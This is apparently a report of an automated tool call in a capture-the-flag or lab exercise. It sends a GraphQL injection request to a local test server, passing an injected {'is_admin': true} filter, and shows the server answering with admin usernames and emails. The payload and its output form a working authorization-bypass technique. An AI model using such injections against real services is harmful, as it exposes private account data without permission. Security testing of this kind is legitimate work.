# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: graphql_inject_is_admin
- **Call ID**: 3KvMV9nwpThgIuD4B3G1Pm8FPwp

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/api/users
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/api/users)
[info] request packet (367 bytes):
POST /api/users HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 135

{"query":"query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}
[info] remote 127.0.0.1:5003 is open
[info] dns: 102ns, connect: 588.529µs, server: 7.080938ms, total: 18.125849ms
[info] response: HTTP/1.1 200 OK (body size: 200)
[info] response packet [size:366] saved to /home/djx/yakit-projects/temp/http-response-3489940475.txt
[info] response packet (366 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:13:29 GMT
Content-Type: application/json
Connection: close
Content-Length: 200

{
  "users": [
    {
      "email": "admin@heytheregotrythis.com",
      "username": "admin"
    },
    {
      "email": "admin2@goodyoutriedsomethingelse.com",
      "username": "admin2"
    }
  ]
}

``````````

## STDERR

(empty)
